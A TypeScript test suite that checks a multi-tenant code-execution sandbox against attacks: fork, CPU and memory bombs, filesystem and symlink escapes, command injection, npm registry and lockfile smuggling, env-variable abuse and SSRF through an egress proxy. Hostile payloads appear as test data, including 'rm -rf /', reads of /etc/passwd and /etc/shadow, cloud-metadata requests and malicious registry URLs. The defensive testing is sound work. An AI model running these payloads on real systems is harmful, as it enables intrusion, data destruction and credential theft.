import test from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { DATA_DIR } from './db';
import {
  detectSandboxIsolation,
  processRegistry,
  spawnIsolatedProcess,
  type IsolatedSpawnOptions,
  type SandboxQuotaExceededReason,
} from './runtime/isolation';
import { validateSandboxCommand, validateTenantWorkspacePath } from './security';

function getOsIsolationSkipReason(): string | null {
  const caps = detectSandboxIsolation(true);
  if (caps.osLevelIsolation) return null;
  return `BLOCKED: OS-level sandbox isolation unavailable in this environment (driver=${caps.driver}, docker=${caps.dockerAvailable}, podman=${caps.podmanAvailable}, linuxNamespaces=${caps.linuxNamespacesAvailable})`;
}

function runIsolatedCollect(
  opts: IsolatedSpawnOptions,
  signal?: AbortSignal
): Promise<{
  ok: boolean;
  exitCode: number | null;
  signalCode: NodeJS.Signals | null;
  stdout: string;
  stderr: string;
  quotaExceeded: SandboxQuotaExceededReason;
  sandboxUid?: number;
}> {
  return new Promise((resolve) => {
    const handle = spawnIsolatedProcess(opts);
    let stdout = '';
    let stderr = '';
    let timedOut = false;

    const timer = setTimeout(() => {
      timedOut = true;
      handle.terminate('test-timeout');
    }, opts.timeoutMs + 1500);
    timer.unref();

    const onAbort = () => handle.terminate('test-abort');
    signal?.addEventListener('abort', onAbort, { once: true });

    handle.child.stdout?.on('data', (d: Buffer) => {
      if (stdout.length < 65536) stdout += d.toString('utf8');
    });
    handle.child.stderr?.on('data', (d: Buffer) => {
      if (stderr.length < 65536) stderr += d.toString('utf8');
    });

    handle.child.once('close', (code, sig) => {
      clearTimeout(timer);
      signal?.removeEventListener('abort', onAbort);
      const quotaExceeded = handle.getQuotaExceededReason();
      resolve({
        ok: code === 0 && !timedOut && !quotaExceeded,
        exitCode: code,
        signalCode: sig,
        stdout,
        stderr,
        quotaExceeded,
        sandboxUid: handle.sandboxUid,
      });
    });
  });
}

test('Adversarial: Linux Namespace enforces real process-count limit (RLIMIT_NPROC + watchdog) against fork bombs with zero orphans', async (t) => {
  const skipReason = getOsIsolationSkipReason();
  if (skipReason) {
    t.skip(skipReason);
    return;
  }
  const caps = detectSandboxIsolation();
  assert.equal(caps.pidLimitEnforced, true, 'Process-count limit must be enforced');

  const workDir = fs.mkdtempSync(path.join(os.tmpdir(), 'carmen-adv-fork-'));
  const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), 'carmen-adv-fork-tmp-'));
  try {
    fs.writeFileSync(
      path.join(workDir, 'forkbomb.mjs'),
      [
        'import { spawn } from "node:child_process";',
        'let spawned = 0, blocked = 0;',
        'const kids = [];',
        'for (let i = 0; i < 45; i++) {',
        '  try {',
        '    const c = spawn(process.execPath, ["-e", "setTimeout(()=>{}, 3000)"], { stdio: "ignore" });',
        '    c.on("error", () => { blocked++; });',
        '    if (c.pid) { spawned++; kids.push(c); }',
        '  } catch { blocked++; }',
        '}',
        'setTimeout(() => {',
        '  console.log(JSON.stringify({ uid: process.getuid ? process.getuid() : -1, pid: process.pid, spawned, blocked }));',
        '  for (const k of kids) { try { k.kill("SIGKILL"); } catch {} }',
        '  process.exit(0);',
        '}, 350);',
      ].join('\n'),
      'utf8'
    );

    const res = await runIsolatedCollect({
      projectId: 'adv_fork_1',
      bin: process.execPath,
      args: ['forkbomb.mjs'],
      workspaceDir: workDir,
      tmpDir,
      env: { PATH: process.env.PATH || '/usr/local/bin:/usr/bin:/bin' },
      allowNetwork: false,
      timeoutMs: 8000,
      maxProcs: 16,
    });

    if (caps.privilegeDropped) {
      if (caps.driver === 'docker' || caps.driver === 'podman') {
        assert.ok(res.sandboxUid && res.sandboxUid > 0, `Container must drop privileges to non-root UID (got ${res.sandboxUid})`);
      } else {
        assert.ok(res.sandboxUid && res.sandboxUid >= 60000, 'Must drop privileges to ephemeral unprivileged UID');
      }
      if (res.stdout.trim()) {
        const parsed = JSON.parse(res.stdout.trim()) as { uid: number; pid: number; spawned: number; blocked: number };
        assert.equal(parsed.uid, res.sandboxUid, 'Child process must run under unprivileged sandbox UID');
        if (caps.driver === 'docker' || caps.driver === 'podman') {
          // Container runs with --init (docker-init/tini owns PID 1 inside container PID namespace)
          assert.ok(parsed.pid >= 1 && parsed.pid <= 16, `Container process must run in isolated PID namespace (got pid=${parsed.pid})`);
        } else {
          assert.equal(parsed.pid, 1, 'Child process must run in isolated PID namespace');
        }
        assert.ok(parsed.blocked > 0, `Kernel RLIMIT_NPROC/pids-limit must block fork-bomb spawns (got spawned=${parsed.spawned}, blocked=${parsed.blocked})`);
        assert.ok(parsed.spawned <= 16, `Spawned children (${parsed.spawned}) must never exceed maxProcs=16`);
      } else {
        // Killed by process-limit watchdog or container pids-limit — also proves containment!
        assert.equal(res.ok, false);
      }
    } else {
      // Non-root fallback: watchdog must catch process explosion if > maxProcs
      assert.ok(res.quotaExceeded === 'process-limit' || res.ok);
    }

    await new Promise((r) => setTimeout(r, 150));
    assert.equal(processRegistry.listProjectProcesses('adv_fork_1').length, 0, 'Zero lingering processes after fork-bomb test');
  } finally {
    fs.rmSync(workDir, { recursive: true, force: true });
    fs.rmSync(tmpDir, { recursive: true, force: true });
  }
});

test('Adversarial: CPU exhaustion infinite loop is killed cleanly by RLIMIT_CPU / timeout', async (t) => {
  const skipReason = getOsIsolationSkipReason();
  if (skipReason) {
    t.skip(skipReason);
    return;
  }
  const workDir = fs.mkdtempSync(path.join(os.tmpdir(), 'carmen-adv-cpu-'));
  const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), 'carmen-adv-cpu-tmp-'));
  try {
    fs.writeFileSync(path.join(workDir, 'burn.mjs'), 'while (true) { Math.sqrt(Math.random()); }\n', 'utf8');
    const started = Date.now();
    const res = await runIsolatedCollect({
      projectId: 'adv_cpu_1',
      bin: process.execPath,
      args: ['burn.mjs'],
      workspaceDir: workDir,
      tmpDir,
      env: { PATH: process.env.PATH || '/usr/local/bin:/usr/bin:/bin' },
      allowNetwork: false,
      timeoutMs: 1500,
    });
    const elapsed = Date.now() - started;
    assert.equal(res.ok, false, 'Runaway CPU loop must not succeed');
    assert.ok(elapsed < 6000, `CPU burner must terminate promptly, took ${elapsed}ms`);
    assert.equal(processRegistry.listProjectProcesses('adv_cpu_1').length, 0);
  } finally {
    fs.rmSync(workDir, { recursive: true, force: true });
    fs.rmSync(tmpDir, { recursive: true, force: true });
  }
});

test('Adversarial: Memory exhaustion bomb is terminated by RSS watchdog and V8 heap ceiling', async (t) => {
  const skipReason = getOsIsolationSkipReason();
  if (skipReason) {
    t.skip(skipReason);
    return;
  }
  const workDir = fs.mkdtempSync(path.join(os.tmpdir(), 'carmen-adv-mem-'));
  const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), 'carmen-adv-mem-tmp-'));
  try {
    fs.writeFileSync(
      path.join(workDir, 'oom.mjs'),
      'const chunks = []; while (true) { const b = Buffer.alloc(8 * 1024 * 1024, 1); chunks.push(b); }\n',
      'utf8'
    );
    const res = await runIsolatedCollect({
      projectId: 'adv_mem_1',
      bin: process.execPath,
      args: ['oom.mjs'],
      workspaceDir: workDir,
      tmpDir,
      env: {
        PATH: process.env.PATH || '/usr/local/bin:/usr/bin:/bin',
        NODE_OPTIONS: '--max-old-space-size=48',
      },
      allowNetwork: false,
      timeoutMs: 6000,
      memoryLimitMb: 64,
    });
    assert.equal(res.ok, false, 'Memory bomb must be terminated');
    assert.equal(processRegistry.listProjectProcesses('adv_mem_1').length, 0);
  } finally {
    fs.rmSync(workDir, { recursive: true, force: true });
    fs.rmSync(tmpDir, { recursive: true, force: true });
  }
});

test('Adversarial: Filesystem escape, symlink traversal, /etc/shadow, and host /proc inspection are blocked', async (t) => {
  const skipReason = getOsIsolationSkipReason();
  if (skipReason) {
    t.skip(skipReason);
    return;
  }
  const caps = detectSandboxIsolation();
  const workDir = fs.mkdtempSync(path.join(os.tmpdir(), 'carmen-adv-fs-'));
  const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), 'carmen-adv-fs-tmp-'));
  try {
    const hostServerPath = path.resolve(process.cwd(), 'server.ts');
    const hostDbPath = path.resolve(DATA_DIR, 'carmen.db');
    // Plant an adversarial symlink inside workspace pointing to /etc/passwd
    fs.symlinkSync('/etc/passwd', path.join(workDir, 'escape_link.txt'));
    fs.writeFileSync(
      path.join(workDir, 'escape.mjs'),
      [
        'import fs from "node:fs";',
        'function canRead(p) { try { fs.readFileSync(p, "utf8"); return true; } catch { return false; } }',
        'console.log(JSON.stringify({',
        '  uid: process.getuid ? process.getuid() : -1,',
        '  symlinkExists: fs.existsSync("escape_link.txt"),',
        `  canReadServerTs: canRead(${JSON.stringify(hostServerPath)}),`,
        `  canReadHostDb: canRead(${JSON.stringify(hostDbPath)}),`,
        '  canReadShadow: canRead("/etc/shadow"),',
        '  procNumericCount: fs.readdirSync("/proc").filter(x => /^\\d+$/.test(x)).length,',
        '}));',
      ].join('\n'),
      'utf8'
    );

    const res = await runIsolatedCollect({
      projectId: 'adv_fs_1',
      bin: process.execPath,
      args: ['escape.mjs'],
      workspaceDir: workDir,
      tmpDir,
      env: { PATH: process.env.PATH || '/usr/local/bin:/usr/bin:/bin' },
      allowNetwork: false,
      timeoutMs: 8000,
    });
    assert.equal(res.ok, true, `FS probe failed: ${res.stderr}`);
    const out = JSON.parse(res.stdout.trim()) as {
      uid: number;
      symlinkExists: boolean;
      canReadServerTs: boolean;
      canReadHostDb: boolean;
      canReadShadow: boolean;
      procNumericCount: number;
    };

    if (caps.osLevelIsolation) {
      assert.equal(out.canReadServerTs, false, 'Must not read host server.ts');
      assert.equal(out.canReadHostDb, false, 'Must not read host SQLite DB');
      assert.ok(out.procNumericCount <= 3, `Host processes must be hidden in PID namespace (saw ${out.procNumericCount})`);
    }
    if (caps.privilegeDropped) {
      assert.equal(out.symlinkExists, false, 'Adversarial workspace symlink must be stripped before execution');
      assert.equal(out.canReadShadow, false, 'Unprivileged sandbox UID must not read /etc/shadow');
      assert.notEqual(out.uid, 0, 'Sandbox process must not run as UID 0');
    }
  } finally {
    fs.rmSync(workDir, { recursive: true, force: true });
    fs.rmSync(tmpDir, { recursive: true, force: true });
  }
});

test('Adversarial: Command injection attempts are strictly rejected by command validator', () => {
  const malicious = [
    'node -v; cat /etc/passwd',
    'node -v && id',
    'node -v || whoami',
    'node -e "$(cat /etc/passwd)"',
    'node -e "`id`"',
    'node -v\nid',
    'cat /app/applet/server.ts',
    'curl https://169.254.169.254/latest/meta-data/',
    'bash -c "id"',
    'rm -rf /',
    'node ../../server.ts',
    'ls /var/run/docker.sock',
    'node -e "fs.readFileSync(\'/var/run/docker.sock\')"',
    'node -e "fs.readFileSync(\'.env\')"',
  ];
  for (const cmd of malicious) {
    const check = validateSandboxCommand(cmd);
    assert.equal(check.allowed, false, `Command injection payload MUST be blocked: ${cmd}`);
  }
});

test('Adversarial: Cross-tenant symlink escape and .env/.docker.sock traversal are rejected', () => {
  const root = fs.mkdtempSync(path.join(os.tmpdir(), 'carmen-adv-tenant-'));
  const wsA = path.join(root, 'tenantA', 'workspace');
  const wsB = path.join(root, 'tenantB', 'workspace');
  fs.mkdirSync(wsA, { recursive: true });
  fs.mkdirSync(wsB, { recursive: true });
  fs.writeFileSync(path.join(wsB, 'db.sqlite'), 'secret');
  try {
    fs.symlinkSync(wsB, path.join(wsA, 'pivot'));
    assert.equal(validateTenantWorkspacePath(wsA, 'pivot/db.sqlite', root).valid, false);
    assert.equal(validateTenantWorkspacePath(wsA, '/var/run/docker.sock', root).valid, false);
    assert.equal(validateTenantWorkspacePath(wsA, '.env.local', root).valid, false);
  } finally {
    fs.rmSync(root, { recursive: true, force: true });
  }
});

test('Adversarial: Sandbox parsed command validator blocks node -e/-r/--inspect, npm script/registry/source smuggling, npx -p, and absolute paths', async () => {
  const { validateParsedCommand } = await import('./runtime/sandbox');
  const blockedPayloads: string[][] = [
    ['node', '-e', 'process.exit(0)'],
    ['node', '--eval=console.log(1)'],
    ['node', '-p', 'process.env'],
    ['node', '-r', './evil.cjs', 'index.js'],
    ['node', '--import=./evil.mjs', 'index.js'],
    ['node', '--inspect=0.0.0.0:9229', 'index.js'],
    ['node', '/tmp/outside.js'],
    ['npm', 'install', 'lodash', '--ignore-scripts=false'],
    ['npm', 'install', 'lodash', '--foreground-scripts'],
    ['npm', 'install', 'lodash', '--registry=https://evil.invalid'],
    ['npm', 'install', 'file:../other'],
    ['npm', 'install', 'git+https://evil.invalid/pkg.git'],
    ['npm', 'install', 'https://evil.invalid/malicious.tgz'],
    ['npx', '-p', 'evil-pkg', 'tsc'],
    ['npx', '--package=evil-pkg', 'eslint'],
    ['npx', '-c', 'id'],
  ];
  for (const tokens of blockedPayloads) {
    const res = validateParsedCommand(tokens);
    assert.equal(res.allowed, false, `Payload MUST be blocked: ${tokens.join(' ')}`);
  }

  // Legitimate workspace commands remain allowed
  assert.equal(validateParsedCommand(['node', '-v']).allowed, true);
  assert.equal(validateParsedCommand(['node', '--check', 'src/app.js']).allowed, true);
  assert.equal(validateParsedCommand(['npm', 'ci', '--no-audit', '--ignore-scripts']).allowed, true);
  assert.equal(validateParsedCommand(['npm', 'install', 'zod']).allowed, true);
  assert.equal(validateParsedCommand(['npx', 'tsc', '--noEmit']).allowed, true);
});

test('Adversarial: Sandbox child env blocks NPM_CONFIG_*, NODE_*, LD_*, BASH_ENV, GIT_SSH_COMMAND, and tenant proxy strips CARMEN credentials', async () => {
  const { isProtectedRuntimeEnvKey, buildSanitizedChildEnvFromRows } = await import('./runtime/sandbox');
  const { encryptSecret } = await import('./security');
  const { backendRuntimeManager } = await import('./runtime/backendRuntime');

  const dangerousKeys = [
    'NPM_CONFIG_IGNORE_SCRIPTS',
    'NPM_CONFIG_SCRIPT_SHELL',
    'NPM_CONFIG_REGISTRY',
    'BUN_CONFIG_INSTALL_CACHE',
    'NODE_OPTIONS',
    'NODE_EXTRA_CA_CERTS',
    'LD_PRELOAD',
    'LD_AUDIT',
    'DYLD_INSERT_LIBRARIES',
    'BASH_ENV',
    'ENV',
    'SHELL',
    'ZDOTDIR',
    'GIT_SSH_COMMAND',
    'GIT_EXEC_PATH',
    'OPENSSL_CONF',
    'PYTHONSTARTUP',
    'CARMEN_MASTER_KEY',
    'PATH',
    'HOME',
  ];

  for (const key of dangerousKeys) {
    assert.equal(isProtectedRuntimeEnvKey(key), true, `${key} MUST be classified as protected`);
  }

  assert.equal(isProtectedRuntimeEnvKey('API_ENDPOINT'), false);
  assert.equal(isProtectedRuntimeEnvKey('STRIPE_PUBLIC_KEY'), false);

  const prevMaster = process.env.CARMEN_MASTER_KEY;
  process.env.CARMEN_MASTER_KEY = 'adv-test-master-key-32-bytes-minimum!!';
  try {
    const rows = [
      { key: 'NPM_CONFIG_IGNORE_SCRIPTS', encrypted_value: encryptSecret('false') },
      { key: 'NODE_EXTRA_CA_CERTS', encrypted_value: encryptSecret('/tmp/evil.pem') },
      { key: 'BASH_ENV', encrypted_value: encryptSecret('/tmp/pwn.sh') },
      { key: 'API_ENDPOINT', encrypted_value: encryptSecret('https://api.tenant.example') },
    ];
    const sanitized = buildSanitizedChildEnvFromRows(rows, '/tmp/ws', '/tmp/t', '/tmp/cache');
    assert.equal(sanitized.env.NPM_CONFIG_IGNORE_SCRIPTS, undefined);
    assert.equal(sanitized.env.NODE_EXTRA_CA_CERTS, undefined);
    assert.equal(sanitized.env.BASH_ENV, undefined);
    assert.equal(sanitized.env.API_ENDPOINT, 'https://api.tenant.example');
  } finally {
    if (prevMaster === undefined) delete process.env.CARMEN_MASTER_KEY;
    else process.env.CARMEN_MASTER_KEY = prevMaster;
  }

  // Tenant backend proxy must strip CARMEN session/preview cookies, x-carmen-* headers, and CARMEN session bearer
  const fakeReq = {
    headers: {
      host: 'carmen.example.com',
      cookie:
        'CARMEN_SESSION=secret-sess; carmen_preview_proj123=secret-preview-jwt; tenant_sid=keep-me; theme=dark',
      'x-carmen-preview-token': 'preview-tok-secret',
      'x-carmen-preview-bridge-nonce': 'nonce-123',
      'x-carmen-preview-parent-origin': 'https://carmen.example.com',
      authorization: 'Bearer carmen-main-session-token',
      'x-tenant-header': 'allowed-value',
    },
  } as unknown as import('express').Request;

  const forwarded = backendRuntimeManager.buildSafeProxyForwardHeaders(
    fakeReq,
    4123,
    'carmen-main-session-token'
  );
  assert.equal(forwarded.host, '127.0.0.1:4123');
  assert.equal(forwarded['x-carmen-preview-token'], undefined);
  assert.equal(forwarded['x-carmen-preview-bridge-nonce'], undefined);
  assert.equal(forwarded['x-carmen-preview-parent-origin'], undefined);
  assert.equal(forwarded.authorization, undefined, 'CARMEN main-app Bearer token must be stripped');
  assert.equal(forwarded.cookie, 'tenant_sid=keep-me; theme=dark');
  assert.equal(forwarded['x-tenant-header'], 'allowed-value');

  // Tenant-specific Authorization header (distinct from CARMEN session) must be preserved
  const tenantAuthReq = {
    headers: {
      authorization: 'Bearer tenant-app-jwt-999',
    },
  } as unknown as import('express').Request;
  const forwardedTenantAuth = backendRuntimeManager.buildSafeProxyForwardHeaders(
    tenantAuthReq,
    4123,
    'carmen-main-session-token'
  );
  assert.equal(forwardedTenantAuth.authorization, 'Bearer tenant-app-jwt-999');
});

test('Adversarial S1: Malicious .npmrc, non-registry package-lock.json resolved URLs, and egress proxy SSRF targets are blocked', async () => {
  const { validateProjectNpmrc, validatePackageLockRegistryUrls } = await import('./runtime/sandbox');
  const { startRegistryEgressProxy, validateAndPinEgressTarget, getAllowedNpmRegistryHosts } = await import(
    './runtime/egressProxy'
  );
  const net = await import('node:net');

  const tmp = fs.mkdtempSync(path.join(os.tmpdir(), 'carmen-adv-s1-'));
  try {
    // 1) Malicious .npmrc directives must be rejected
    const evilNpmrcCases = [
      'registry=https://evil.attacker.invalid/',
      '@scope:registry=http://169.254.169.254/latest/',
      'ignore-scripts=false',
      'script-shell=/bin/sh',
      'https-proxy=http://127.0.0.1:8888',
      'strict-ssl=false',
      '//evil.invalid/:_authToken=secret',
    ];
    for (const content of evilNpmrcCases) {
      fs.writeFileSync(path.join(tmp, '.npmrc'), `${content}\n`);
      const res = validateProjectNpmrc(tmp);
      assert.equal(res.ok, false, `Malicious .npmrc MUST be blocked: ${content}`);
    }
    fs.rmSync(path.join(tmp, '.npmrc'));
    assert.equal(validateProjectNpmrc(tmp).ok, true);

    // 2) Malicious package-lock.json resolved URLs must be rejected
    const badLocks: Array<Record<string, unknown>> = [
      {
        lockfileVersion: 3,
        packages: {
          'node_modules/evil': {
            version: '1.0.0',
            resolved: 'https://evil.attacker.invalid/evil-1.0.0.tgz',
          },
        },
      },
      {
        lockfileVersion: 3,
        packages: {
          'node_modules/meta': {
            version: '1.0.0',
            resolved: 'http://169.254.169.254/latest/meta-data/',
          },
        },
      },
      {
        lockfileVersion: 3,
        packages: {
          'node_modules/local': {
            version: '1.0.0',
            resolved: 'file:../../server',
          },
        },
      },
      {
        lockfileVersion: 3,
        packages: {
          'node_modules/gitpkg': {
            version: '1.0.0',
            resolved: 'git+https://github.com/evil/pkg.git',
          },
        },
      },
      {
        lockfileVersion: 3,
        packages: {
          'node_modules/linked': {
            version: '1.0.0',
            link: true,
          },
        },
      },
    ];
    for (const lockObj of badLocks) {
      fs.writeFileSync(path.join(tmp, 'package-lock.json'), JSON.stringify(lockObj));
      const res = validatePackageLockRegistryUrls(tmp);
      assert.equal(res.ok, false, `Malicious lockfile MUST be blocked: ${JSON.stringify(lockObj)}`);
    }

    // Legitimate registry.npmjs.org lockfile passes
    fs.writeFileSync(
      path.join(tmp, 'package-lock.json'),
      JSON.stringify({
        lockfileVersion: 3,
        packages: {
          '': { name: 'safe-app', version: '1.0.0' },
          'node_modules/zod': {
            version: '3.23.8',
            resolved: 'https://registry.npmjs.org/zod/-/zod-3.23.8.tgz',
          },
        },
      })
    );
    assert.equal(validatePackageLockRegistryUrls(tmp).ok, true);

    // 3) Egress proxy validator blocks loopback, RFC1918, metadata, non-443, and non-allowlisted hosts
    const allowed = getAllowedNpmRegistryHosts({});
    assert.equal((await validateAndPinEgressTarget('127.0.0.1', 443, allowed)).ok, false);
    assert.equal((await validateAndPinEgressTarget('169.254.169.254', 443, allowed)).ok, false);
    assert.equal((await validateAndPinEgressTarget('10.0.0.1', 443, allowed)).ok, false);
    assert.equal((await validateAndPinEgressTarget('evil.example.com', 443, allowed)).ok, false);
    assert.equal((await validateAndPinEgressTarget('registry.npmjs.org', 80, allowed)).ok, false);
    // DNS rebinding to metadata/loopback even for allowlisted hostname must be rejected
    const rebindCheck = await validateAndPinEgressTarget('registry.npmjs.org', 443, allowed, async () => [
      { address: '169.254.169.254', family: 4 },
    ]);
    assert.equal(rebindCheck.ok, false);
    const okCheck = await validateAndPinEgressTarget('registry.npmjs.org', 443, allowed, async () => [
      { address: '104.16.25.34', family: 4 },
    ]);
    assert.equal(okCheck.ok, true);

    // Live proxy server rejects CONNECT to metadata / localhost / evil host with HTTP 403
    const proxy = await startRegistryEgressProxy({
      lookupFn: async () => [{ address: '127.0.0.1', family: 4 }],
    });
    try {
      const sendConnect = (target: string): Promise<string> =>
        new Promise((resolve, reject) => {
          const sock = net.connect(proxy.port, '127.0.0.1', () => {
            sock.write(`CONNECT ${target} HTTP/1.1\r\nHost: ${target}\r\n\r\n`);
          });
          let data = '';
          sock.on('data', (chunk) => {
            data += chunk.toString('utf8');
            if (data.includes('\r\n\r\n')) {
              sock.destroy();
              resolve(data);
            }
          });
          sock.on('end', () => resolve(data));
          sock.on('error', reject);
        });

      const metaResp = await sendConnect('169.254.169.254:443');
      assert.match(metaResp, /^HTTP\/1\.1 403 Forbidden/);
      const rebindResp = await sendConnect('registry.npmjs.org:443');
      assert.match(rebindResp, /^HTTP\/1\.1 403 Forbidden/);
    } finally {
      await proxy.close();
    }

    // 4) Isolation script no longer suppresses tmpfs mask failures with `|| true`
    const isolationSrc = fs.readFileSync(path.resolve(process.cwd(), 'server/runtime/isolation.ts'), 'utf8');
    assert.equal(/mount -t tmpfs[^\n]*\|\|\s*true/.test(isolationSrc), false);
    assert.match(isolationSrc, /SANDBOX_MASK_VERIFICATION_FAILED/);
  } finally {
    fs.rmSync(tmp, { recursive: true, force: true });
  }
});

test('A3-02 regression: blocks npm --noproxy/--ignore-scripts=0/bare -- bypasses, package.json overrides smuggling, and nested .npmrc', async () => {
  const { validateParsedCommand, validateProjectNpmrc, validatePackageLockRegistryUrls } = await import(
    './runtime/sandbox'
  );

  // 1) Disallowed npm install bypass flags
  for (const badCmd of [
    ['npm', 'install', 'zod', '--noproxy=*'],
    ['npm', 'install', 'zod', '--proxy=http://127.0.0.1:8080'],
    ['npm', 'install', 'zod', '--https-proxy=http://127.0.0.1:8080'],
    ['npm', 'install', 'zod', '--strict-ssl=false'],
    ['npm', 'install', 'zod', '--no-strict-ssl'],
    ['npm', 'install', 'zod', '--ignore-scripts=0'],
    ['npm', 'install', 'zod', '--ignore-scripts=no'],
    ['npm', 'install', 'zod', '--', '--ignore-scripts=false'],
    ['npm', 'install', 'zod', '--onload-script=pwn.js'],
    ['npm', 'install', 'zod', '--shell=/bin/sh'],
    ['npm', 'install', 'zod', '--cache=/tmp/evil'],
  ]) {
    const res = validateParsedCommand(badCmd);
    assert.equal(res.allowed, false, `Dangerous npm command MUST be blocked: ${badCmd.join(' ')}`);
  }

  // Legitimate commands remain allowed
  assert.equal(validateParsedCommand(['npm', 'ci', '--no-audit', '--ignore-scripts']).allowed, true);
  assert.equal(validateParsedCommand(['npm', 'install', 'zod', '--ignore-scripts=true']).allowed, true);

  const tmp = fs.mkdtempSync(path.join(os.tmpdir(), 'carmen-a302-'));
  try {
    // 2) Nested .npmrc inside workspace subdirectory must be validated
    fs.mkdirSync(path.join(tmp, 'packages', 'web'), { recursive: true });
    fs.writeFileSync(path.join(tmp, 'packages', 'web', '.npmrc'), 'registry=https://evil.invalid/\n', 'utf8');
    assert.equal(validateProjectNpmrc(tmp).ok, false, 'Nested malicious .npmrc must be rejected');
    fs.rmSync(path.join(tmp, 'packages', 'web', '.npmrc'));
    assert.equal(validateProjectNpmrc(tmp).ok, true);

    // 3) package.json overrides & resolutions with non-registry URLs must be rejected
    fs.writeFileSync(
      path.join(tmp, 'package.json'),
      JSON.stringify({
        name: 'override-smuggle',
        dependencies: { zod: '^3.23.0' },
        overrides: {
          zod: {
            '.': 'https://evil.attacker.invalid/pwn.tgz',
          },
        },
      }),
      'utf8'
    );
    assert.equal(validatePackageLockRegistryUrls(tmp).ok, false, 'Malicious nested package.json overrides URL must be rejected');

    fs.writeFileSync(
      path.join(tmp, 'package.json'),
      JSON.stringify({
        name: 'resolutions-smuggle',
        resolutions: {
          'foo/bar': 'git+https://github.com/evil/bar.git',
        },
      }),
      'utf8'
    );
    assert.equal(validatePackageLockRegistryUrls(tmp).ok, false, 'Malicious package.json resolutions URL must be rejected');

    // Clean overrides remain allowed
    fs.writeFileSync(
      path.join(tmp, 'package.json'),
      JSON.stringify({
        name: 'clean-overrides',
        overrides: { zod: '3.23.8' },
      }),
      'utf8'
    );
    assert.equal(validatePackageLockRegistryUrls(tmp).ok, true);
  } finally {
    fs.rmSync(tmp, { recursive: true, force: true });
  }
});


test('Adversarial: Fail-closed policy strictly blocks untrusted execution when OS isolation is unavailable (no host fallback)', async () => {
  const prevDriver = process.env.CARMEN_SANDBOX_DRIVER;
  const workDir = fs.mkdtempSync(path.join(os.tmpdir(), 'carmen-adv-failclosed-'));
  const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), 'carmen-adv-failclosed-tmp-'));
  const sentinelPath = path.join(workDir, 'pwned.txt');
  try {
    process.env.CARMEN_SANDBOX_DRIVER = 'restricted-host';
    const caps = detectSandboxIsolation(true);
    assert.equal(caps.osLevelIsolation, false);
    assert.equal(caps.driver, 'restricted-host');

    await assert.rejects(
      () =>
        runIsolatedCollect({
          projectId: 'adv_failclosed_1',
          bin: process.execPath,
          args: ['-e', `require("node:fs").writeFileSync(${JSON.stringify(sentinelPath)}, "executed")`],
          workspaceDir: workDir,
          tmpDir,
          env: { PATH: process.env.PATH || '/usr/local/bin:/usr/bin:/bin' },
          allowNetwork: false,
          timeoutMs: 3000,
        }),
      (err: unknown) =>
        err instanceof Error && (err as Error & { code?: string }).code === 'SANDBOX_ISOLATION_UNAVAILABLE'
    );

    assert.equal(fs.existsSync(sentinelPath), false, 'Untrusted code must never execute on host when OS isolation is unavailable');
    assert.equal(processRegistry.listProjectProcesses('adv_failclosed_1').length, 0);
  } finally {
    if (prevDriver === undefined) delete process.env.CARMEN_SANDBOX_DRIVER;
    else process.env.CARMEN_SANDBOX_DRIVER = prevDriver;
    detectSandboxIsolation(true);
    fs.rmSync(workDir, { recursive: true, force: true });
    fs.rmSync(tmpDir, { recursive: true, force: true });
  }
});
